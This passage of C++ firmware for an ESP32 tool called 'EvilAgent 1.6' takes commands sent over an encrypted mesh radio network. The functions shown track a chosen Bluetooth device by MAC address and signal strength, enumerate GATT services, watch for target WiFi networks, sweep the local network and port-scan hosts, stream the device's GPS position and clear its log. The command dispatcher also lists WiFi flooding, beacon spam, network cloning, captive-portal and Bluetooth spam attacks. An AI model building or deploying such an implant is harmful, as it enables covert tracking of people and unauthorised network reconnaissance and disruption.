      off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s,%s,%d;",
                      name.c_str(), d.getAddress().toString().c_str(), d.getRSSI());
      cnt++;
    }
  }
  BLEDevice::deinit(true);
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", cnt);
  char data[600]; snprintf(data, sizeof(data), "%s%s", header, buf);
  sendMultiResult(from, "BLE_FLIPPER", data);
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_FLIPPER", "FAIL|BLE disabled");
  sendResult(from, rsp);
#endif
}

static void execBleTrack(uint32_t from, const char* macStr) {
#ifndef EVIL_BLE_DISABLED
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_TRACK", "STARTED"); sendResult(from, rsp); }
  BLEDevice::init("");
  BLEScan* scan = BLEDevice::getScan();
  scan->setActiveScan(true);
  char buf[256] = ""; int off = 0, readings = 0;
  timedRunning = true;
  for (int round = 0; round < 10 && !cancelTimed; round++) {
    BLEScanResults* results = scan->start(1, false);
    int total = results ? results->getCount() : 0;
    for (int i = 0; i < total; i++) {
      BLEAdvertisedDevice d = results->getDevice(i);
      if (strcasecmp(d.getAddress().toString().c_str(), macStr) == 0) {
        off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%d,", d.getRSSI());
        readings++;
        break;
      }
    }
    scan->clearResults();
  }
  timedRunning = false;
  BLEDevice::deinit(true);
  char data[320]; snprintf(data, sizeof(data), "DONE|readings=%d|rssi=[%s]", readings, buf);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_TRACK", data);
  sendResult(from, rsp);
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_TRACK", "FAIL|BLE disabled");
  sendResult(from, rsp);
#endif
}

static void execBleGatt(uint32_t from, const char* macStr) {
#ifndef EVIL_BLE_DISABLED
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_GATT", "STARTED"); sendResult(from, rsp); }
  BLEDevice::init("");
  BLEClient* client = BLEDevice::createClient();
  BLEAddress addr(macStr);
  char buf[1024] = ""; int off = 0;
  if (client->connect(addr)) {
    auto* svcs = client->getServices();
    if (svcs) {
      for (auto& kv : *svcs) {
        off += snprintf(buf + off, sizeof(buf) - (size_t)off, "svc=%s;", kv.first.c_str());
        if (off >= (int)sizeof(buf) - 40) break;
      }
    }
    client->disconnect();
  } else {
    snprintf(buf, sizeof(buf), "FAIL|connect failed");
  }
  delete client;
  BLEDevice::deinit(true);
  sendMultiResult(from, "BLE_GATT", buf[0] ? buf : "DONE|no services");
#else
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "BLE_GATT", "FAIL|BLE disabled");
  sendResult(from, rsp);
#endif
}

// ---- Recon / Surveillance ----
static void execSurvey(uint32_t from) {
  execWifiScan(from);
  pumpDelay(200);
  execBleScan(from);
}

static void execWatch(uint32_t from, const char* target) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WATCH", "STARTED"); sendResult(from, rsp); }
  bool found = false;
  timedRunning = true;
  uint32_t end = millis() + 120000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    WiFi.mode(WIFI_STA);
    int n = WiFi.scanNetworks(false, true, false, 200);
    bool nowFound = false;
    for (int i = 0; i < n; i++) {
      if (strcasestr(WiFi.SSID(i).c_str(), target) || strcasestr(WiFi.BSSIDstr(i).c_str(), target)) {
        nowFound = true; break;
      }
    }
    WiFi.scanDelete();
    WiFi.mode(WIFI_OFF);
    if (nowFound && !found) {
      found = true;
      char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WATCH", "FOUND");
      sendResult(from, rsp);
    } else if (!nowFound && found) {
      found = false;
      char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WATCH", "GONE");
      sendResult(from, rsp);
    }
    pumpDelay(10000);
  }
  timedRunning = false;
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "WATCH", "DONE");
  sendResult(from, rsp);
}

static void execSweep(uint32_t from) {
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "SWEEP", "STARTED"); sendResult(from, rsp); }
  char prevMacs[512] = "";
  timedRunning = true;
  uint32_t end = millis() + 300000;
  int sweepN = 0;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    WiFi.mode(WIFI_STA);
    int n = WiFi.scanNetworks(false, true, false, 200);
    char curMacs[512] = ""; int coff = 0;
    for (int i = 0; i < n && coff < (int)sizeof(curMacs) - 20; i++) {
      coff += snprintf(curMacs + coff, sizeof(curMacs) - (size_t)coff, "%s;", WiFi.BSSIDstr(i).c_str());
    }
    WiFi.scanDelete();
    WiFi.mode(WIFI_OFF);
    if (sweepN > 0 && strcmp(curMacs, prevMacs) != 0) {
      char delta[200]; snprintf(delta, sizeof(delta), "CHANGE|sweep=%d|nets=%d", sweepN, n);
      char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "SWEEP", delta);
      sendResult(from, rsp);
    }
    snprintf(prevMacs, sizeof(prevMacs), "%s", curMacs);
    sweepN++;
    pumpDelay(60000);
  }
  timedRunning = false;
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "SWEEP", "DONE");
  sendResult(from, rsp);
}

// ---- Network ----
static bool requireWifi(uint32_t from, const char* cmd) {
  if (WiFi.status() != WL_CONNECTED) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), cmd, "ERROR|not connected");
    sendResult(from, rsp); return false;
  }
  return true;
}

static void execNetScan(uint32_t from) {
  if (!requireWifi(from, "NET_SCAN")) return;
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "NET_SCAN", "STARTED"); sendResult(from, rsp); }
  IPAddress local = WiFi.localIP();
  IPAddress sub = WiFi.subnetMask();
  uint32_t base = (uint32_t)local & (uint32_t)sub;
  char buf[1024] = ""; int off = 0, found = 0;
  for (uint32_t i = 1; i < 255 && off < (int)sizeof(buf) - 40; i++) {
    IPAddress target(base | i);
    if (target == local) continue;
    WiFiClient c;
    c.setTimeout(100);
    if (c.connect(target, 80) || c.connect(target, 443) || c.connect(target, 22)) {
      off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s;", target.toString().c_str());
      found++;
      c.stop();
    }
    if (found % 5 == 0) meshservice::pump();
  }
  char header[32]; snprintf(header, sizeof(header), "DONE|%d|", found);
  char data[1200]; snprintf(data, sizeof(data), "%s%s", header, buf);
  sendMultiResult(from, "NET_SCAN", data);
}

static void execPortScan(uint32_t from, const char* param) {
  if (!requireWifi(from, "PORT_SCAN")) return;
  char ipStr[20] = ""; char portsStr[128] = "";
  const char* pipe = strchr(param, '|');
  if (!pipe) { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "PORT_SCAN", "FAIL|format: ip|ports"); sendResult(from, rsp); return; }
  int n = (int)(pipe - param); if (n > 15) n = 15;
  memcpy(ipStr, param, (size_t)n); ipStr[n] = 0;
  snprintf(portsStr, sizeof(portsStr), "%s", pipe + 1);
  IPAddress target;
  if (!target.fromString(ipStr)) { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "PORT_SCAN", "FAIL|bad IP"); sendResult(from, rsp); return; }
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "PORT_SCAN", "STARTED"); sendResult(from, rsp); }
  // parse ports: "80,443,22" or "1-100"
  int ports[100]; int nPorts = 0;
  char* dash = strchr(portsStr, '-');
  if (dash) {
    int lo = atoi(portsStr), hi = atoi(dash + 1);
    for (int p = lo; p <= hi && nPorts < 100; p++) ports[nPorts++] = p;
  } else {
    char tmp[128]; snprintf(tmp, sizeof(tmp), "%s", portsStr);
    char* tok = strtok(tmp, ",");
    while (tok && nPorts < 100) { ports[nPorts++] = atoi(tok); tok = strtok(nullptr, ","); }
  }
  char buf[512] = ""; int boff = 0, openCnt = 0;
  for (int i = 0; i < nPorts; i++) {
    WiFiClient c; c.setTimeout(1000);
    if (c.connect(target, (uint16_t)ports[i])) {
      boff += snprintf(buf + boff, sizeof(buf) - (size_t)boff, "%d,", ports[i]);
      openCnt++;
      c.stop();
    }
    if (i % 10 == 0) meshservice::pump();
  }
  char data[600]; snprintf(data, sizeof(data), "DONE|open=%d|%s", openCnt, buf);
  sendMultiResult(from, "PORT_SCAN", data);
}

static void execNetInfo(uint32_t from) {
  if (!requireWifi(from, "NET_INFO")) return;
  char data[200]; snprintf(data, sizeof(data), "IP=%s|GW=%s|MASK=%s|DNS=%s|MAC=%s",
                           WiFi.localIP().toString().c_str(),
                           WiFi.gatewayIP().toString().c_str(),
                           WiFi.subnetMask().toString().c_str(),
                           WiFi.dnsIP().toString().c_str(),
                           WiFi.macAddress().c_str());
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "NET_INFO", data);
  sendResult(from, rsp);
}

// ---- System ----
static void execStatus(uint32_t from) {
  int batt = boardBattery();
  uint32_t heap = ESP.getFreeHeap();
  uint32_t up = millis() / 1000;
  char gps[48] = "no fix";
  if (meshnode::mesh()) {
    MtMesh* m = meshnode::mesh();
    if (m->hasFix) snprintf(gps, sizeof(gps), "%.6f,%.6f", m->fixLatI * 1e-7, m->fixLonI * 1e-7);
  }
  char data[200];
  snprintf(data, sizeof(data), "batt=%d%%|heap=%luK|up=%lus|gps=%s|pwr=%s|fw=EvilAgent 1.6",
           batt, (unsigned long)(heap / 1024), (unsigned long)up, gps, powerSave ? "SAVE" : "NORMAL");
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "STATUS", data);
  sendResult(from, rsp);
}

static void execPing(uint32_t from) {
  uint32_t up = millis() / 1000;
  char data[64]; snprintf(data, sizeof(data), "PONG|uptime=%lus", (unsigned long)up);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "PING", data);
  sendResult(from, rsp);
}

static void execRestart(uint32_t from) {
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "RESTART", "OK");
  sendResult(from, rsp);
  delay(500);
  ESP.restart();
}

static void execGps(uint32_t from) {
  char gps[48] = "no fix";
  if (meshnode::mesh() && meshnode::mesh()->hasFix) {
    MtMesh* m = meshnode::mesh();
    snprintf(gps, sizeof(gps), "%.6f,%.6f,alt=%ld,sat=?", m->fixLatI * 1e-7, m->fixLonI * 1e-7, (long)m->fixAlt);
  }
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "GPS", gps);
  sendResult(from, rsp);
}

static void execGpsTrack(uint32_t from, const char* param) {
  int interval = atoi(param);
  if (interval < 10) interval = 10;
  if (interval > 300) interval = 300;
  { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "GPS_TRACK", "STARTED"); sendResult(from, rsp); }
  timedRunning = true;
  uint32_t end = millis() + 300000;
  while ((int32_t)(end - millis()) > 0 && !cancelTimed) {
    char gps[48] = "no fix";
    if (meshnode::mesh() && meshnode::mesh()->hasFix) {
      MtMesh* m = meshnode::mesh();
      snprintf(gps, sizeof(gps), "%.6f,%.6f", m->fixLatI * 1e-7, m->fixLonI * 1e-7);
    }
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "GPS_TRACK", gps);
    sendResult(from, rsp);
    pumpDelay((uint32_t)interval * 1000);
  }
  timedRunning = false;
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "GPS_TRACK", "DONE");
  sendResult(from, rsp);
}

static uint32_t pumpInterval = 10;
static uint32_t lastPumpMs = 0;

static void execPowerSave(uint32_t from, const char* param) {
  if (strcmp(param, "on") == 0 || strcmp(param, "ON") == 0) {
    powerSave = true;
    boardSetBrightness(10);
    screenOnUntil = 0;
    pumpInterval = 200;
  } else {
    powerSave = false;
    int br = storage().cfgInt("brightness", 89);
    boardSetBrightness((br < 0 ? 89 : br) * 100 / 255);
    pumpInterval = 10;
  }
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "POWER_SAVE", powerSave ? "ON" : "OFF");
  sendResult(from, rsp);
}

static void execSleep(uint32_t from, const char* param) {
  int minutes = atoi(param);
  if (minutes < 1) minutes = 1;
  if (minutes > 60) minutes = 60;
  char data[48]; snprintf(data, sizeof(data), "OK|waking in %d min", minutes);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "SLEEP", data);
  sendResult(from, rsp);
  // flush TX queue before sleeping
  for (int i = 0; i < 20; i++) { meshservice::pump(); delay(50); }
  esp_sleep_enable_timer_wakeup((uint64_t)minutes * 60ULL * 1000000ULL);
  esp_deep_sleep_start();
  // deep sleep restarts the chip — radio reinits on boot via begin()
}

static void execVolume(uint32_t from, const char* param) {
  int vol = atoi(param);
  if (vol < 0) vol = 0;
  if (vol > 255) vol = 255;
  boardSetBrightness(vol * 100 / 255);
  char data[32]; snprintf(data, sizeof(data), "OK|volume=%d", vol);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "VOLUME", data);
  sendResult(from, rsp);
}

static void execMute(uint32_t from, const char* param) {
  const char* key = nullptr;
  if (strcmp(param, "all") == 0) key = "mesh_mute_all";
  else if (strcmp(param, "public") == 0) key = "mesh_mute_public";
  else if (strcmp(param, "private") == 0) key = "mesh_mute_private";
  if (!key) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "MUTE", "FAIL|use all/public/private");
    sendResult(from, rsp); return;
  }
  int cur = storage().cfgInt(key, 0);
  storage().cfgSetStr(key, cur ? "0" : "1");
  char data[64]; snprintf(data, sizeof(data), "OK|%s=%s", key, cur ? "0" : "1");
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "MUTE", data);
  sendResult(from, rsp);
}

static void execLogDump(uint32_t from) {
  if (!storage().sdOk()) { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "LOG_DUMP", "FAIL|no SD"); sendResult(from, rsp); return; }
  fs::File f = storage().open(LOG_PATH, "r");
  if (!f) { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "LOG_DUMP", "FAIL|no log"); sendResult(from, rsp); return; }
  char lines[20][180]; int nLines = 0;
  while (f.available()) {
    String l = f.readStringUntil('\n'); l.trim();
    if (l.length() > 0) { snprintf(lines[nLines % 20], 180, "%s", l.c_str()); nLines++; }
  }
  f.close();
  char buf[2048] = ""; int off = 0;
  int start = nLines > 20 ? nLines - 20 : 0;
  for (int i = start; i < nLines && off < (int)sizeof(buf) - 200; i++) {
    off += snprintf(buf + off, sizeof(buf) - (size_t)off, "%s;", lines[i % 20]);
  }
  sendMultiResult(from, "LOG_DUMP", buf[0] ? buf : "empty");
}

static void execLogClear(uint32_t from) {
  if (storage().sdOk()) storage().remove(LOG_PATH);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "LOG_CLEAR", "OK");
  sendResult(from, rsp);
}

static void execConfigGet(uint32_t from, const char* key) {
  String val = storage().cfgStr(key, "");
  char data[128]; snprintf(data, sizeof(data), "%s=%s", key, val.c_str());
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "CONFIG_GET", data);
  sendResult(from, rsp);
}

static void execConfigSet(uint32_t from, const char* param) {
  const char* pipe = strchr(param, '|');
  if (!pipe) { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "CONFIG_SET", "FAIL|format: key|value"); sendResult(from, rsp); return; }
  char key[64]; int n = (int)(pipe - param); if (n > 63) n = 63;
  memcpy(key, param, (size_t)n); key[n] = 0;
  storage().cfgSetStr(key, pipe + 1);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "CONFIG_SET", "OK");
  sendResult(from, rsp);
}

static void execSchedule(uint32_t from, const char* param) {
  const char* pipe = strchr(param, '|');
  if (!pipe) { char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "SCHEDULE", "FAIL|format: minutes|CMD"); sendResult(from, rsp); return; }
  int minutes = atoi(param);
  if (minutes < 1) minutes = 1;
  if (minutes > 60) minutes = 60;
  const char* cmdText = pipe + 1;
  // parse the scheduled command
  char fullCmd[128]; snprintf(fullCmd, sizeof(fullCmd), "%s%s", rc::CMD_PREFIX, cmdText);
  rc::Parsed test;
  if (!rc::parseCommand(fullCmd, &test) || test.cmd == rc::CMD_UNKNOWN) {
    char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "SCHEDULE", "FAIL|unknown command");
    sendResult(from, rsp); return;
  }
  schedCmd = test.cmd;
  snprintf(schedParam, sizeof(schedParam), "%s", test.param);
  schedFireMs = millis() + (uint32_t)minutes * 60000;
  schedFrom = from;
  char data[80]; snprintf(data, sizeof(data), "OK|%s in %d min", cmdText, minutes);
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "SCHEDULE", data);
  sendResult(from, rsp);
}

static void execIdentify(uint32_t from) {
  char rsp[rc::MAX_PAYLOAD]; rc::formatResult(rsp, sizeof(rsp), "IDENTIFY", "OK");
  sendResult(from, rsp);
#ifdef EVIL_AGENT
  Display& d = *board().display;
  for (int i = 0; i < 5; i++) {
    d.clear(0xFFFF); d.flush(); delay(200);
    d.clear(0x0000); d.flush(); delay(200);
  }
  if (powerSave) screenOnUntil = millis() + 3000;
#endif
}

static void handleCommand(uint32_t from, const rc::Parsed& p);

// ---- command dispatch ----
static void handleCommand(uint32_t from, const rc::Parsed& p) {
#ifdef EVIL_AGENT
  snprintf(notifyLine, sizeof(notifyLine), "CMD: %s from !%04lx",
           p.cmd < rc::CMD_COUNT ? rc::kCmds[p.cmd].name : "?", (unsigned long)(from & 0xFFFF));
  notifyUntil = millis() + 2000;
  if (powerSave) { screenOnUntil = millis() + 5000; boardSetBrightness(50); }
#endif

  const char* cmdName = p.cmd < rc::CMD_COUNT ? rc::kCmds[p.cmd].name : "?";

  switch (p.cmd) {
    // WiFi Recon
    case rc::CMD_WIFI_SCAN:       execWifiScan(from); break;
    case rc::CMD_WIFI_STATUS:     execWifiStatus(from); break;
    case rc::CMD_WIFI_CLIENTS:    execWifiClients(from, p.param); break;
    case rc::CMD_WIFI_MONITOR:    execWifiMonitor(from, p.param); break;
    case rc::CMD_WIFI_PROBE:      execWifiProbe(from); break;
    case rc::CMD_WIFI_SIGNAL:     execWifiSignal(from, p.param); break;
    case rc::CMD_WIFI_CONNECT:    execWifiConnect(from, p.param); break;
    case rc::CMD_WIFI_DISCONNECT: execWifiDisconnect(from); break;
    // WiFi Active
    case rc::CMD_WIFI_FLOOD:      execWifiFlood(from, p.param); break;
    case rc::CMD_WIFI_FLOOD_ALL:  execWifiFloodAll(from, p.param); break;
    case rc::CMD_WIFI_BEACON:     execWifiBeacon(from, p.param); break;
    case rc::CMD_WIFI_CLONE:      execWifiClone(from, p.param); break;
    case rc::CMD_WIFI_RESPOND:    execWifiRespond(from); break;
    case rc::CMD_WIFI_PORTAL:     execWifiPortal(from, p.param); break;
    // Bluetooth
    case rc::CMD_BLE_SCAN:        execBleScan(from); break;
    case rc::CMD_BLE_STATUS:      execBleStatus(from); break;
    case rc::CMD_BLE_FLOOD:       execBleFlood(from, p.param); break;
    case rc::CMD_BLE_APPLE:       execBleApple(from); break;
    case rc::CMD_BLE_FINDMY:      execBleFindMy(from, p.param); break;
    case rc::CMD_BLE_FLIPPER:     execBleFlipper(from); break;
    case rc::CMD_BLE_TRACK:       execBleTrack(from, p.param); break;
    case rc::CMD_BLE_GATT:        execBleGatt(from, p.param); break;
    // Recon
    case rc::CMD_SURVEY:          execSurvey(from); break;
    case rc::CMD_WATCH:           execWatch(from, p.param); break;
    case rc::CMD_SWEEP:           execSweep(from); break;
    // Network
    case rc::CMD_NET_SCAN:        execNetScan(from); break;
    case rc::CMD_PORT_SCAN:       execPortScan(from, p.param); break;
    case rc::CMD_NET_INFO:        execNetInfo(from); break;
    // System
    case rc::CMD_STATUS:          execStatus(from); break;
    case rc::CMD_RESTART:         execRestart(from); break;
    case rc::CMD_PING:            execPing(from); break;
    case rc::CMD_GPS:             execGps(from); break;
    case rc::CMD_GPS_TRACK:       execGpsTrack(from, p.param); break;
    case rc::CMD_POWER_SAVE:      execPowerSave(from, p.param); break;
    case rc::CMD_SLEEP:           execSleep(from, p.param); break;
    case rc::CMD_VOLUME:          execVolume(from, p.param); break;
    case rc::CMD_MUTE:            execMute(from, p.param); break;
    case rc::CMD_LOG_DUMP:        execLogDump(from); break;
    case rc::CMD_LOG_CLEAR:       execLogClear(from); break;
    case rc::CMD_CONFIG_GET:      execConfigGet(from, p.param); break;
    case rc::CMD_CONFIG_SET:      execConfigSet(from, p.param); break;
    case rc::CMD_SCHEDULE:        execSchedule(from, p.param); break;
    case rc::CMD_IDENTIFY:        execIdentify(from); break;
    default: {
      char rsp[rc::MAX_PAYLOAD];
      rc::formatUnknown(rsp, sizeof(rsp), p.param[0] ? p.param : "empty");
      sendResult(from, rsp);
    } break;
  }

  snprintf(lastCmd, sizeof(lastCmd), "%s from !%04lx",
           cmdName, (unsigned long)(from & 0xFFFF));
  const char* logResult = "OK";
  if (p.cmd == rc::CMD_GPS || p.cmd == rc::CMD_GPS_TRACK) logResult = "OK|coords=masked";
  logToSd(from, cmdName, logResult);
}

static int lastChatIdx = 0;

static void checkIncoming() {
  MtMesh* m = meshnode::mesh();
  if (!m) return;

  while (lastChatIdx < m->nChat) {
    MtChat* c = &m->chat[lastChatIdx];
    lastChatIdx++;
    if (!rc::isCommand(c->text)) continue;
    if (!c->pki || c->to == 0xFFFFFFFF) continue;
    rc::Parsed p;
    if (!rc::parseCommand(c->text, &p)) continue;

    // timed command cancellation: a new command interrupts a running timed command
    if (timedRunning) {
      cancelTimed = true;
      uint32_t wait = millis();
      while (timedRunning && millis() - wait < 5000) { delay(10); }
      cancelTimed = false;
    }

    if (busy && !rc::isTimed(p.cmd)) {
      // instant command while instant is running -> BUSY
      char rsp[rc::MAX_PAYLOAD];
      rc::formatBusy(rsp, sizeof(rsp));
      sendResult(c->from, rsp);
      logToSd(c->from, c->text + rc::PREFIX_LEN, "BUSY");
      continue;
    }

    busy = true;
    handleCommand(c->from, p);
    busy = false;
  }
}

#ifdef EVIL_AGENT
// ---- display (Agent only) ----
static void drawStatus(Display& d) {
  d.clear(BG);
  d.setText(TITLE, BG, 1.2f);
  d.text(6, 2, "EvilAgent 1.6");

  int y = 20;
  auto line = [&](Color fg, const char* label, const char* val) {
    d.setText(DIM, BG, 1.0f); d.text(6, y, label);
    d.setText(fg, BG, 1.0f);  d.text(6 + 6 * ((int)strlen(label) + 1), y, val);
    y += 12;
  };

  char buf[48];
  bool running = meshservice::running();
  line(running ? GR : RD, "Mesh:", running ? "listening" : "starting...");
  if (meshnode::mesh()) {
    snprintf(buf, sizeof(buf), "%d nodes", meshnode::mesh()->nNodes);
    line(WHT, "Nodes:", buf);
  }
  int batt = boardBattery();
  snprintf(buf, sizeof(buf), "%d%%", batt < 0 ? 0 : batt);
  line(batt < 20 ? RD : GR, "Batt:", buf);
  uint32_t up = millis() / 1000;
  snprintf(buf, sizeof(buf), "%lu:%02lu:%02lu", (unsigned long)(up / 3600), (unsigned long)(up / 60 % 60), (unsigned long)(up % 60));
  line(WHT, "Up:", buf);
  snprintf(buf, sizeof(buf), "%luK", (unsigned long)(ESP.getFreeHeap() / 1024));
  line(WHT, "Heap:", buf);
  line(powerSave ? OR : GR, "Power:", powerSave ? "SAVER" : "NORMAL");
  line(CY, "Last:", lastCmd);

  if (schedFireMs && (int32_t)(schedFireMs - millis()) > 0) {
    snprintf(buf, sizeof(buf), "sched: %s in %lus", rc::kCmds[schedCmd].name, (unsigned long)((schedFireMs - millis()) / 1000));
    line(YE, "", buf);
  }

  if (millis() < notifyUntil) {
    d.setText(YE, BG, 1.0f);
    d.text(6, d.height() - 24, notifyLine);
  }
  d.setText(DIM, BG, 1.0f);
  d.text(6, d.height() - 12, "h=help  l=log");
  d.flush();
}

static void drawHelp(Display& d) {
  d.clear(BG);
  d.setText(TITLE, BG, 1.0f);
  d.text(6, 2, "EvilAgent 1.6 - Commands");
  int y = 14;
  auto line = [&](Color fg, const char* s) { d.setText(fg, BG, 1.0f); d.text(6, y, s); y += 9; };
  rc::CmdCategory lastCat = (rc::CmdCategory)255;
  for (int i = 0; i < rc::CMD_COUNT && y < d.height() - 14; i++) {
    if (rc::kCmds[i].cat != lastCat) {
      lastCat = rc::kCmds[i].cat;
      line(YE, rc::catName(lastCat));
    }
    char l[48]; snprintf(l, sizeof(l), " %s", rc::kCmds[i].name);
    line(CY, l);
  }
  d.setText(DIM, BG, 1.0f);
  d.text(6, d.height() - 12, "Press any key to return");
  d.flush();
}

static void drawLog(Display& d) {
  d.clear(BG);
  d.setText(TITLE, BG, 1.0f);
  d.text(6, 2, "Command Log");
  if (!storage().sdOk()) {
    d.setText(RD, BG, 1.0f); d.text(6, 20, "No SD card"); d.flush(); return;
  }
  fs::File f = storage().open(LOG_PATH, "r");
  if (!f) { d.setText(DIM, BG, 1.0f); d.text(6, 20, "No log yet"); d.flush(); return; }
  char lines[20][48]; int nLines = 0;
  while (f.available() && nLines < 20) {
    String l = f.readStringUntil('\n'); l.trim();
    if (l.length() > 0) { snprintf(lines[nLines % 20], 48, "%s", l.c_str()); nLines++; }
  }
  f.close();
  int start = nLines > 20 ? nLines - 20 : 0;
  int y = 16;
  d.setText(DIM, BG, 1.0f);
  for (int i = start; i < nLines && y < d.height() - 14; i++) {
    d.text(6, y, lines[i % 20]);
    y += 10;
  }
  d.setText(DIM, BG, 1.0f);
  d.text(6, d.height() - 12, "Press any key to return");
  d.flush();
}

// ---- entry points ----
static void begin() {
  boardBegin();
  bool sd = storage().begin();
  if (sd) {
    String cfg;
    if (storage().readText("/evil/config/config.txt", cfg)) {
      int start = 0, n = (int)cfg.length();
      while (start < n) {
        int nl = cfg.indexOf('\n', start);
        if (nl < 0) nl = n;
        String line = cfg.substring(start, nl); start = nl + 1;
        line.trim();
        int eq = line.indexOf('=');
        if (eq <= 0 || line.startsWith("#")) continue;
        String key = line.substring(0, eq); key.trim();
        String val = line.substring(eq + 1);
        storage().cfgLoad(key.c_str(), val);
      }
    }
  }
  int br = storage().cfgInt("brightness", 89);
  boardSetBrightness((br < 0 ? 89 : br) * 100 / 255);
  loadTheme(storage().cfgStr("selectedTheme", "/evil/theme.ini").c_str());

  Display& d = *board().display;
  d.clear(BG);
  d.setText(TITLE, BG, 1.5f);
  d.text(6, 30, "EvilAgent 1.6");
  d.setText(DIM, BG, 1.0f);
  d.text(6, 60, "Starting mesh...");
  d.flush();

  meshservice::begin();
  d.setAutoBuffer(true);
  d.setTransientBuffer(true);

  for (int i = 0; i < 1500 && !meshservice::running(); i++) {
    meshservice::pump();
    delay(10);
  }
  if (meshnode::mesh()) lastChatIdx = meshnode::mesh()->nChat;

  drawStatus(d);
  Serial.printf("[EvilAgent] boot ok heap=%uK mesh=%d cmds=%d\n",
                (unsigned)(ESP.getFreeHeap() / 1024), meshservice::running() ? 1 : 0, rc::CMD_COUNT);
}

static void loop() {
  uint32_t now = millis();
  if (!powerSave || (int32_t)(now - lastPumpMs) >= (int32_t)pumpInterval) {
    meshservice::pump();
    lastPumpMs = now;
  }

  board().input->update();
  char key = board().input->nextChar();
  Nav nav = board().input->next();

  // scheduled command check
  if (schedFireMs && (int32_t)(millis() - schedFireMs) >= 0) {
    uint32_t from = schedFrom;
    rc::Parsed sp; sp.cmd = schedCmd; snprintf(sp.param, sizeof(sp.param), "%s", schedParam);
    schedFireMs = 0; schedCmd = rc::CMD_UNKNOWN;
    busy = true;
    handleCommand(from, sp);
    busy = false;
  }

  // power save: dim screen after timeout
  if (powerSave && screenOnUntil && millis() > screenOnUntil) {
    boardSetBrightness(10);
    screenOnUntil = 0;
  }

  if (page == STATUS) {
    checkIncoming();
    if (key == 'h' || key == 'H') { page = HELP; drawHelp(*board().display); return; }
    if (key == 'l' || key == 'L') { page = LOG_VIEW; drawLog(*board().display); return; }
    uint32_t interval = powerSave ? 10000 : 2500;
    if (millis() - lastRefresh >= interval || millis() < notifyUntil) {
      drawStatus(*board().display);
      lastRefresh = millis();
    }
  } else if (page == HELP) {
    if (key || nav != Nav::NONE) { page = STATUS; lastRefresh = 0; }
  } else if (page == LOG_VIEW) {
    if (key || nav != Nav::NONE) { page = STATUS; lastRefresh = 0; }
  }
}

#endif  // EVIL_AGENT (display + entry points)

}  // namespace agent
}  // namespace evil
#endif  // EVIL_AGENT || EVIL_MANAGED
